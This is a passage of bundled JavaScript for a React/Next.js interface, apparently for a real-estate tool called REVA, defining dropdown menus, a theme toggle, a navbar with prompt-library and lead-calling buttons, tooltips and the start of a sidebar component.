            className: cn("z-50 min-w-[8rem] overflow-hidden rounded-md border bg-popover p-1 text-popover-foreground shadow-md", "data-[state=open]:animate-in data-[state=closed]:animate-out data-[state=closed]:fade-out-0 data-[state=open]:fade-in-0 data-[state=closed]:zoom-out-95 data-[state=open]:zoom-in-95 data-[side=bottom]:slide-in-from-top-2 data-[side=left]:slide-in-from-right-2 data-[side=right]:slide-in-from-left-2 data-[side=top]:slide-in-from-bottom-2", className)
        }, props))
    });
});
DropdownMenuContent.displayName = DropdownMenuPrimitive.Content.displayName;
var DropdownMenuItem = React3.forwardRef(function(_param, ref) {
    var className = _param.className, inset = _param.inset, props = _object_without_properties(_param, [
        "className",
        "inset"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.Item, _object_spread({
        ref: ref,
        className: cn("relative flex cursor-default select-none items-center gap-2 rounded-sm px-2 py-1.5 text-sm outline-none transition-colors focus:bg-accent focus:text-accent-foreground data-[disabled]:pointer-events-none data-[disabled]:opacity-50 [&>svg]:size-4 [&>svg]:shrink-0", inset && "pl-8", className)
    }, props));
});
DropdownMenuItem.displayName = DropdownMenuPrimitive.Item.displayName;
var DropdownMenuCheckboxItem = React3.forwardRef(function(_param, ref) {
    var className = _param.className, children = _param.children, checked = _param.checked, props = _object_without_properties(_param, [
        "className",
        "children",
        "checked"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsxs)(DropdownMenuPrimitive.CheckboxItem, _object_spread_props(_object_spread({
        ref: ref,
        className: cn("relative flex cursor-default select-none items-center rounded-sm py-1.5 pl-8 pr-2 text-sm outline-none transition-colors focus:bg-accent focus:text-accent-foreground data-[disabled]:pointer-events-none data-[disabled]:opacity-50", className),
        checked: checked
    }, props), {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime3.jsx)("span", {
                className: "absolute left-2 flex h-3.5 w-3.5 items-center justify-center",
                children: /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.ItemIndicator, {
                    children: /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(import_lucide_react2.Check, {
                        className: "h-4 w-4"
                    })
                })
            }),
            children
        ]
    }));
});
DropdownMenuCheckboxItem.displayName = DropdownMenuPrimitive.CheckboxItem.displayName;
var DropdownMenuRadioItem = React3.forwardRef(function(_param, ref) {
    var className = _param.className, children = _param.children, props = _object_without_properties(_param, [
        "className",
        "children"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsxs)(DropdownMenuPrimitive.RadioItem, _object_spread_props(_object_spread({
        ref: ref,
        className: cn("relative flex cursor-default select-none items-center rounded-sm py-1.5 pl-8 pr-2 text-sm outline-none transition-colors focus:bg-accent focus:text-accent-foreground data-[disabled]:pointer-events-none data-[disabled]:opacity-50", className)
    }, props), {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime3.jsx)("span", {
                className: "absolute left-2 flex h-3.5 w-3.5 items-center justify-center",
                children: /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.ItemIndicator, {
                    children: /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(import_lucide_react2.Circle, {
                        className: "h-2 w-2 fill-current"
                    })
                })
            }),
            children
        ]
    }));
});
DropdownMenuRadioItem.displayName = DropdownMenuPrimitive.RadioItem.displayName;
var DropdownMenuLabel = React3.forwardRef(function(_param, ref) {
    var className = _param.className, inset = _param.inset, props = _object_without_properties(_param, [
        "className",
        "inset"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.Label, _object_spread({
        ref: ref,
        className: cn("px-2 py-1.5 text-sm font-semibold", inset && "pl-8", className)
    }, props));
});
DropdownMenuLabel.displayName = DropdownMenuPrimitive.Label.displayName;
var DropdownMenuSeparator = React3.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsx)(DropdownMenuPrimitive.Separator, _object_spread({
        ref: ref,
        className: cn("-mx-1 my-1 h-px bg-muted", className)
    }, props));
});
DropdownMenuSeparator.displayName = DropdownMenuPrimitive.Separator.displayName;
var DropdownMenuShortcut = function(_param) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime3.jsx)("span", _object_spread({
        className: cn("ml-auto text-xs tracking-widest opacity-60", className)
    }, props));
};
DropdownMenuShortcut.displayName = "DropdownMenuShortcut";
// src/components/navbar/theme-toggle.tsx
var import_jsx_runtime4 = require("react/jsx-runtime");
function ThemeToggle(param) {
    var className = param.className, _param_collapsed = param.collapsed, collapsed = _param_collapsed === void 0 ? false : _param_collapsed;
    var _ref = (0, import_next_themes.useTheme)(), theme = _ref.theme, setTheme = _ref.setTheme;
    var _React4_useState = _sliced_to_array(React4.useState(false), 2), mounted = _React4_useState[0], setMounted = _React4_useState[1];
    React4.useEffect(function() {
        setMounted(true);
    }, []);
    if (!mounted) {
        return null;
    }
    var Icon = theme === "dark" ? import_lucide_react3.Moon : theme === "system" ? import_lucide_react3.Monitor : import_lucide_react3.Sun;
    return /* @__PURE__ */ (0, import_jsx_runtime4.jsxs)(DropdownMenu, {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(DropdownMenuTrigger, {
                asChild: true,
                children: collapsed ? /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(Button, {
                    variant: "ghost",
                    size: "sm",
                    className: "flex justify-center",
                    children: /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(Icon, {
                        className: "h-4 w-4"
                    })
                }) : /* @__PURE__ */ (0, import_jsx_runtime4.jsxs)(Button, {
                    variant: "ghost",
                    size: "sm",
                    className: className,
                    children: [
                        /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(Icon, {
                            className: "h-[1.2rem] w-[1.2rem]"
                        }),
                        /* @__PURE__ */ (0, import_jsx_runtime4.jsx)("span", {
                            className: "ml-2",
                            children: "Theme"
                        })
                    ]
                })
            }),
            /* @__PURE__ */ (0, import_jsx_runtime4.jsxs)(DropdownMenuContent, {
                align: "end",
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime4.jsxs)(DropdownMenuItem, {
                        onClick: function() {
                            return setTheme("light");
                        },
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(import_lucide_react3.Sun, {
                                className: "mr-2 h-4 w-4"
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime4.jsx)("span", {
                                children: "Light"
                            }),
                            theme === "light" && /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(import_lucide_react3.Check, {
                                className: "ml-2 h-4 w-4"
                            })
                        ]
                    }),
                    /* @__PURE__ */ (0, import_jsx_runtime4.jsxs)(DropdownMenuItem, {
                        onClick: function() {
                            return setTheme("dark");
                        },
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(import_lucide_react3.Moon, {
                                className: "mr-2 h-4 w-4"
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime4.jsx)("span", {
                                children: "Dark"
                            }),
                            theme === "dark" && /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(import_lucide_react3.Check, {
                                className: "ml-2 h-4 w-4"
                            })
                        ]
                    }),
                    /* @__PURE__ */ (0, import_jsx_runtime4.jsxs)(DropdownMenuItem, {
                        onClick: function() {
                            return setTheme("system");
                        },
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(import_lucide_react3.Monitor, {
                                className: "mr-2 h-4 w-4"
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime4.jsx)("span", {
                                children: "System"
                            }),
                            theme === "system" && /* @__PURE__ */ (0, import_jsx_runtime4.jsx)(import_lucide_react3.Check, {
                                className: "ml-2 h-4 w-4"
                            })
                        ]
                    })
                ]
            })
        ]
    });
}
// src/components/navbar/navbar.tsx
var import_next_themes2 = require("next-themes");
var import_image = __toESM(require("next/image"));
var import_jsx_runtime5 = require("react/jsx-runtime");
function Navbar(param) {
    var onSelectPrompt = param.onSelectPrompt, onWriteClick = param.onWriteClick, _param_logoLight = param.logoLight, logoLight = _param_logoLight === void 0 ? "/REVA - dark.svg" : _param_logoLight, _param_logoDark = param.logoDark, logoDark = _param_logoDark === void 0 ? "/reVA.svg" : _param_logoDark, _param_navItems = param.navItems, navItems = _param_navItems === void 0 ? [
        {
            href: "/",
            label: "Home"
        },
        {
            href: "/about",
            label: "About"
        },
        {
            href: "/services",
            label: "Services"
        },
        {
            href: "/contact",
            label: "Contact"
        }
    ] : _param_navItems, actionButtons = param.actionButtons, promptMenuComponent = param.promptMenuComponent;
    var _ref = _sliced_to_array((0, import_react.useState)(false), 2), isScrolled = _ref[0], setIsScrolled = _ref[1];
    var _ref1 = _sliced_to_array((0, import_react.useState)(false), 2), isPromptMenuOpen = _ref1[0], setIsPromptMenuOpen = _ref1[1];
    var _ref2 = _sliced_to_array((0, import_react.useState)(false), 2), isLoggedIn = _ref2[0], setIsLoggedIn = _ref2[1];
    var theme = (0, import_next_themes2.useTheme)().theme;
    var promptMenuRef = (0, import_react.useRef)(null);
    var pathname = (0, import_navigation.usePathname)();
    (0, import_react.useEffect)(function() {
        var handleScroll = function() {
            setIsScrolled(window.scrollY > 10);
        };
        window.addEventListener("scroll", handleScroll);
        return function() {
            return window.removeEventListener("scroll", handleScroll);
        };
    }, []);
    (0, import_react.useEffect)(function() {
        var handleClickOutside = function(event) {
            if (promptMenuRef.current && !promptMenuRef.current.contains(event.target)) {
                setIsPromptMenuOpen(false);
            }
        };
        document.addEventListener("mousedown", handleClickOutside);
        return function() {
            return document.removeEventListener("mousedown", handleClickOutside);
        };
    }, []);
    var handlePromptSelect = function(prompt) {
        if (onSelectPrompt) {
            onSelectPrompt(prompt);
            setIsPromptMenuOpen(false);
        }
    };
    var handleAuthClick = function() {
        setIsLoggedIn(!isLoggedIn);
    };
    return /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("header", {
        className: cn("fixed top-0 left-0 right-0 z-50 transition-all duration-300", isScrolled ? "bg-background/80 backdrop-blur-lg border-b shadow-sm" : "bg-transparent"),
        children: /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("div", {
            className: "px-4 pr-8",
            children: /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("div", {
                className: "flex h-16 items-center justify-between",
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_link.default, {
                        href: "/",
                        className: "flex items-center space-x-2",
                        children: theme === "light" ? /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_image.default, {
                            src: logoLight,
                            alt: "Logo",
                            width: 100,
                            height: 50
                        }) : /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_image.default, {
                            src: logoDark,
                            alt: "Logo",
                            width: 100,
                            height: 50
                        })
                    }),
                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("div", {
                        className: "hidden md:flex items-center space-x-1",
                        children: [
                            navItems.map(function(item) {
                                return /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(NavItem, {
                                    href: item.href,
                                    isActive: pathname === item.href,
                                    children: item.label
                                }, item.href);
                            }),
                            promptMenuComponent && /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("div", {
                                ref: promptMenuRef,
                                className: "relative",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("button", {
                                        className: cn("relative px-3 py-2 rounded-md text-sm font-medium transition-colors flex items-center", isPromptMenuOpen ? "text-primary" : "text-foreground/70 hover:text-foreground hover:bg-accent"),
                                        onClick: function() {
                                            return setIsPromptMenuOpen(!isPromptMenuOpen);
                                        },
                                        onMouseEnter: function() {
                                            return setIsPromptMenuOpen(true);
                                        },
                                        children: [
                                            "GPT Prompts",
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.ChevronDown, {
                                                className: "ml-1 h-4 w-4"
                                            })
                                        ]
                                    }),
                                    isPromptMenuOpen && promptMenuComponent
                                ]
                            })
                        ]
                    }),
                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("div", {
                        className: "flex items-center space-x-2",
                        children: [
                            actionButtons || /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(import_jsx_runtime5.Fragment, {
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Button, {
                                        variant: "outline",
                                        size: "icon",
                                        onClick: onWriteClick,
                                        className: "hidden md:flex relative group",
                                        "data-write-button": "true",
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.PenLine, {
                                                className: "h-5 w-5"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "sr-only",
                                                children: "Write"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "absolute inset-x-0 -bottom-10 px-2 py-1 bg-background border rounded text-xs whitespace-nowrap opacity-0 group-hover:opacity-100 transition-opacity shadow-lg",
                                                children: "Prompt Library"
                                            })
                                        ]
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Button, {
                                        variant: "outline",
                                        size: "icon",
                                        className: "relative group",
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.Phone, {
                                                className: "h-5 w-5"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "sr-only",
                                                children: "Lead Calling"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "absolute -top-2 -right-2 w-4 h-4 bg-destructive rounded-full flex items-center justify-center text-[10px] text-destructive-foreground",
                                                children: "3"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "absolute inset-x-0 -bottom-10 px-2 py-1 bg-background border rounded text-xs whitespace-nowrap opacity-0 group-hover:opacity-100 transition-opacity shadow-lg",
                                                children: "Lead Calling"
                                            })
                                        ]
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Button, {
                                        variant: "outline",
                                        size: "icon",
                                        className: "relative group",
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.Sofa, {
                                                className: "h-5 w-5"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "sr-only",
                                                children: "Virtual Staging"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "absolute inset-x-0 -bottom-10 px-2 py-1 bg-background border rounded text-xs whitespace-nowrap opacity-0 group-hover:opacity-100 transition-opacity shadow-lg",
                                                children: "Virtual Staging"
                                            })
                                        ]
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Button, {
                                        variant: "outline",
                                        size: "icon",
                                        className: "relative group",
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.Camera, {
                                                className: "h-5 w-5"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "sr-only",
                                                children: "Headshots"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                className: "absolute inset-x-0 -bottom-10 px-2 py-1 bg-background border rounded text-xs whitespace-nowrap opacity-0 group-hover:opacity-100 transition-opacity shadow-lg",
                                                children: "Headshots"
                                            })
                                        ]
                                    })
                                ]
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("div", {
                                className: "flex pl-8",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(ThemeToggle, {
                                        className: "w-full justify-start",
                                        collapsed: true
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(Button, {
                                        variant: "default",
                                        size: "sm",
                                        className: "ml-2 hidden sm:flex items-center gap-1.5",
                                        onClick: handleAuthClick,
                                        children: /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(import_jsx_runtime5.Fragment, {
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.LogOut, {
                                                    className: "h-4 w-4"
                                                }),
                                                /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                    children: "Log Out"
                                                })
                                            ]
                                        })
                                    })
                                ]
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("div", {
                                className: "md:hidden",
                                children: /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Sheet, {
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(SheetTrigger, {
                                            asChild: true,
                                            children: /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Button, {
                                                variant: "ghost",
                                                size: "icon",
                                                children: [
                                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.Menu, {
                                                        className: "h-5 w-5"
                                                    }),
                                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                        className: "sr-only",
                                                        children: "Menu"
                                                    })
                                                ]
                                            })
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(SheetContent, {
                                            side: "right",
                                            className: "w-[300px] sm:w-[400px]",
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(SheetHeader, {
                                                    children: [
                                                        /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(SheetTitle, {
                                                            children: "Menu"
                                                        }),
                                                        /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(SheetDescription, {
                                                            children: "Navigate to different sections of the site."
                                                        })
                                                    ]
                                                }),
                                                /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("div", {
                                                    className: "py-6 space-y-4",
                                                    children: [
                                                        /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Button, {
                                                            variant: "outline",
                                                            className: "w-full justify-start gap-2",
                                                            onClick: onWriteClick,
                                                            "data-write-button": "true",
                                                            children: [
                                                                /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.PenLine, {
                                                                    className: "h-4 w-4"
                                                                }),
                                                                "Prompt Library"
                                                            ]
                                                        }),
                                                        /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)("nav", {
                                                            className: "flex flex-col space-y-1",
                                                            children: [
                                                                navItems.map(function(item) {
                                                                    return /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(MobileNavItem, {
                                                                        href: item.href,
                                                                        isActive: pathname === item.href,
                                                                        children: item.label
                                                                    }, item.href);
                                                                }),
                                                                promptMenuComponent && /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(MobileNavItem, {
                                                                    href: "/gpt-prompts",
                                                                    isActive: pathname === "/gpt-prompts",
                                                                    children: "GPT Prompts"
                                                                })
                                                            ]
                                                        }),
                                                        /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("div", {
                                                            className: "pt-4 border-t",
                                                            children: /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(Button, {
                                                                variant: "default",
                                                                className: "w-full flex items-center justify-center gap-1.5",
                                                                onClick: handleAuthClick,
                                                                children: [
                                                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(ThemeToggle, {
                                                                        className: "w-full justify-start",
                                                                        collapsed: true
                                                                    }),
                                                                    /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(import_jsx_runtime5.Fragment, {
                                                                        children: [
                                                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_lucide_react4.LogOut, {
                                                                                className: "h-4 w-4"
                                                                            }),
                                                                            /* @__PURE__ */ (0, import_jsx_runtime5.jsx)("span", {
                                                                                children: "Log Out"
                                                                            })
                                                                        ]
                                                                    })
                                                                ]
                                                            })
                                                        })
                                                    ]
                                                })
                                            ]
                                        })
                                    ]
                                })
                            })
                        ]
                    })
                ]
            })
        })
    });
}
function NavItem(param) {
    var href = param.href, isActive = param.isActive, children = param.children;
    return /* @__PURE__ */ (0, import_jsx_runtime5.jsxs)(import_link.default, {
        href: href,
        className: cn("relative px-3 py-2 rounded-md text-sm font-medium transition-colors", isActive ? "text-primary" : "text-foreground/70 hover:text-foreground hover:bg-accent"),
        children: [
            children,
            isActive && /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_framer_motion.motion.div, {
                className: "absolute bottom-0 left-0 right-0 h-0.5 bg-primary",
                layoutId: "navbar-indicator",
                transition: {
                    type: "spring",
                    bounce: 0.2,
                    duration: 0.6
                }
            })
        ]
    });
}
function MobileNavItem(param) {
    var href = param.href, isActive = param.isActive, children = param.children;
    return /* @__PURE__ */ (0, import_jsx_runtime5.jsx)(import_link.default, {
        href: href,
        className: cn("flex items-center px-3 py-2 rounded-md text-sm font-medium transition-colors", isActive ? "bg-accent text-accent-foreground" : "hover:bg-accent hover:text-accent-foreground"),
        children: children
    });
}
// src/components/navbar/navbar-wrapper.tsx
var import_react2 = require("react");
var import_jsx_runtime6 = require("react/jsx-runtime");
function NavbarWrapper(param) {
    var logoLight = param.logoLight, logoDark = param.logoDark, navItems = param.navItems, actionButtons = param.actionButtons, promptModalComponent = param.promptModalComponent, promptMenuComponent = param.promptMenuComponent;
    var _ref = _sliced_to_array((0, import_react2.useState)(false), 2), isPromptModalOpen = _ref[0], setPromptModalOpen = _ref[1];
    return /* @__PURE__ */ (0, import_jsx_runtime6.jsxs)(import_jsx_runtime6.Fragment, {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime6.jsx)(Navbar, {
                onWriteClick: function() {
                    return setPromptModalOpen(true);
                },
                logoLight: logoLight,
                logoDark: logoDark,
                navItems: navItems,
                actionButtons: actionButtons,
                promptMenuComponent: promptMenuComponent
            }),
            promptModalComponent && /* @__PURE__ */ (0, import_jsx_runtime6.jsx)("div", {
                className: isPromptModalOpen ? "block" : "hidden",
                children: promptModalComponent
            })
        ]
    });
}
// src/components/sidebar/sidebar-left.tsx
var import_image2 = __toESM(require("next/image"));
// src/components/ui/sidebar.tsx
var React9 = __toESM(require("react"));
var import_react_slot2 = require("@radix-ui/react-slot");
var import_class_variance_authority3 = require("class-variance-authority");
// src/components/ui/input.tsx
var React5 = __toESM(require("react"));
var import_jsx_runtime7 = require("react/jsx-runtime");
var Input = React5.forwardRef(function(_param, ref) {
    var className = _param.className, type = _param.type, props = _object_without_properties(_param, [
        "className",
        "type"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime7.jsx)("input", _object_spread({
        type: type,
        className: cn("flex h-9 w-full rounded-md border border-input bg-transparent px-3 py-1 text-base shadow-sm transition-colors file:border-0 file:bg-transparent file:text-sm file:font-medium file:text-foreground placeholder:text-muted-foreground focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring disabled:cursor-not-allowed disabled:opacity-50 md:text-sm", className),
        ref: ref
    }, props));
});
Input.displayName = "Input";
// src/components/ui/separator.tsx
var React6 = __toESM(require("react"));
var SeparatorPrimitive = __toESM(require("@radix-ui/react-separator"));
var import_jsx_runtime8 = require("react/jsx-runtime");
var Separator2 = React6.forwardRef(function(_param, ref) {
    var className = _param.className, _param_orientation = _param.orientation, orientation = _param_orientation === void 0 ? "horizontal" : _param_orientation, _param_decorative = _param.decorative, decorative = _param_decorative === void 0 ? true : _param_decorative, props = _object_without_properties(_param, [
        "className",
        "orientation",
        "decorative"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime8.jsx)(SeparatorPrimitive.Root, _object_spread({
        ref: ref,
        decorative: decorative,
        orientation: orientation,
        className: cn("shrink-0 bg-border", orientation === "horizontal" ? "h-[1px] w-full" : "h-full w-[1px]", className)
    }, props));
});
Separator2.displayName = SeparatorPrimitive.Root.displayName;
// src/components/ui/skeleton.tsx
var import_jsx_runtime9 = require("react/jsx-runtime");
function Skeleton(_param) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime9.jsx)("div", _object_spread({
        className: cn("animate-pulse rounded-md bg-primary/10", className)
    }, props));
}
// src/components/ui/tooltip.tsx
var React7 = __toESM(require("react"));
var TooltipPrimitive = __toESM(require("@radix-ui/react-tooltip"));
var import_jsx_runtime10 = require("react/jsx-runtime");
var TooltipProvider = TooltipPrimitive.Provider;
var Tooltip = TooltipPrimitive.Root;
var TooltipTrigger = TooltipPrimitive.Trigger;
var TooltipContent = React7.forwardRef(function(_param, ref) {
    var className = _param.className, _param_sideOffset = _param.sideOffset, sideOffset = _param_sideOffset === void 0 ? 4 : _param_sideOffset, props = _object_without_properties(_param, [
        "className",
        "sideOffset"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime10.jsx)(TooltipPrimitive.Portal, {
        children: /* @__PURE__ */ (0, import_jsx_runtime10.jsx)(TooltipPrimitive.Content, _object_spread({
            ref: ref,
            sideOffset: sideOffset,
            className: cn("z-50 overflow-hidden rounded-md bg-primary px-3 py-1.5 text-xs text-primary-foreground animate-in fade-in-0 zoom-in-95 data-[state=closed]:animate-out data-[state=closed]:fade-out-0 data-[state=closed]:zoom-out-95 data-[side=bottom]:slide-in-from-top-2 data-[side=left]:slide-in-from-right-2 data-[side=right]:slide-in-from-left-2 data-[side=top]:slide-in-from-bottom-2", className)
        }, props))
    });
});
TooltipContent.displayName = TooltipPrimitive.Content.displayName;
// src/components/ui/sidebar.tsx
var import_react_icons = require("@radix-ui/react-icons");
// src/hooks/use-mobile.tsx
var React8 = __toESM(require("react"));
var MOBILE_BREAKPOINT = 768;
function useIsMobile() {
    var _React8_useState = _sliced_to_array(React8.useState(void 0), 2), isMobile = _React8_useState[0], setIsMobile = _React8_useState[1];
    React8.useEffect(function() {
        var mql = window.matchMedia("(max-width: ".concat(MOBILE_BREAKPOINT - 1, "px)"));
        var onChange = function() {
            setIsMobile(window.innerWidth < MOBILE_BREAKPOINT);
        };
        mql.addEventListener("change", onChange);
        setIsMobile(window.innerWidth < MOBILE_BREAKPOINT);
        return function() {
            return mql.removeEventListener("change", onChange);
        };
    }, []);
    return !!isMobile;
}
// src/components/ui/sidebar.tsx
var import_jsx_runtime11 = require("react/jsx-runtime");
var SIDEBAR_COOKIE_NAME = "sidebar_state";
var SIDEBAR_COOKIE_MAX_AGE = 60 * 60 * 24 * 7;
var SIDEBAR_WIDTH = "16rem";
var SIDEBAR_WIDTH_MOBILE = "18rem";
var SIDEBAR_WIDTH_ICON = "3rem";
var SIDEBAR_KEYBOARD_SHORTCUT = "b";
var SidebarContext = React9.createContext(null);
function useSidebar() {
    var context = React9.useContext(SidebarContext);
    if (!context) {
        throw new Error("useSidebar must be used within a SidebarProvider.");
    }
    return context;
}
var SidebarProvider = React9.forwardRef(function(_param, ref) {
    var _param_defaultOpen = _param.defaultOpen, defaultOpen = _param_defaultOpen === void 0 ? true : _param_defaultOpen, openProp = _param.open, setOpenProp = _param.onOpenChange, className = _param.className, style = _param.style, children = _param.children, props = _object_without_properties(_param, [
        "defaultOpen",
        "open",
        "onOpenChange",
        "className",
        "style",
        "children"
    ]);
    var isMobile = useIsMobile();
    var _React9_useState = _sliced_to_array(React9.useState(false), 2), openMobile = _React9_useState[0], setOpenMobile = _React9_useState[1];
    var _React9_useState1 = _sliced_to_array(React9.useState(defaultOpen), 2), _open = _React9_useState1[0], _setOpen = _React9_useState1[1];
    var open = openProp !== null && openProp !== void 0 ? openProp : _open;
    var setOpen = React9.useCallback(function(value) {
        var openState = typeof value === "function" ? value(open) : value;
        if (setOpenProp) {
            setOpenProp(openState);
        } else {
            _setOpen(openState);
        }
        document.cookie = "".concat(SIDEBAR_COOKIE_NAME, "=").concat(openState, "; path=/; max-age=").concat(SIDEBAR_COOKIE_MAX_AGE);
    }, [
        setOpenProp,
        open
    ]);
    var toggleSidebar = React9.useCallback(function() {
        return isMobile ? setOpenMobile(function(open2) {
            return !open2;
        }) : setOpen(function(open2) {
            return !open2;
        });
    }, [
        isMobile,
        setOpen,
        setOpenMobile
    ]);
    React9.useEffect(function() {
        var handleKeyDown = function(event) {
            if (event.key === SIDEBAR_KEYBOARD_SHORTCUT && (event.metaKey || event.ctrlKey)) {
                event.preventDefault();
                toggleSidebar();
            }
        };
        window.addEventListener("keydown", handleKeyDown);
        return function() {
            return window.removeEventListener("keydown", handleKeyDown);
        };
    }, [
        toggleSidebar
    ]);
    var state = open ? "expanded" : "collapsed";
    var contextValue = React9.useMemo(function() {
        return {
            state: state,
            open: open,
            setOpen: setOpen,
            isMobile: isMobile,
            openMobile: openMobile,
            setOpenMobile: setOpenMobile,
            toggleSidebar: toggleSidebar
        };
    }, [
        state,
        open,
        setOpen,
        isMobile,
        openMobile,
        setOpenMobile,
        toggleSidebar
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(SidebarContext.Provider, {
        value: contextValue,
        children: /* @__PURE__ */ (0, import_jsx_runtime11.jsx)(TooltipProvider, {
            delayDuration: 0,
            children: /* @__PURE__ */ (0, import_jsx_runtime11.jsx)("div", _object_spread_props(_object_spread({
                style: _object_spread({
                    "--sidebar-width": SIDEBAR_WIDTH,
                    "--sidebar-width-icon": SIDEBAR_WIDTH_ICON
                }, style),
                className: cn("group/sidebar-wrapper flex min-h-svh w-full has-[[data-variant=inset]]:bg-sidebar", className),
                ref: ref
            }, props), {
                children: children
            }))
        })
    });
});
SidebarProvider.displayName = "SidebarProvider";
var Sidebar = React9.forwardRef(function(_param, ref) {
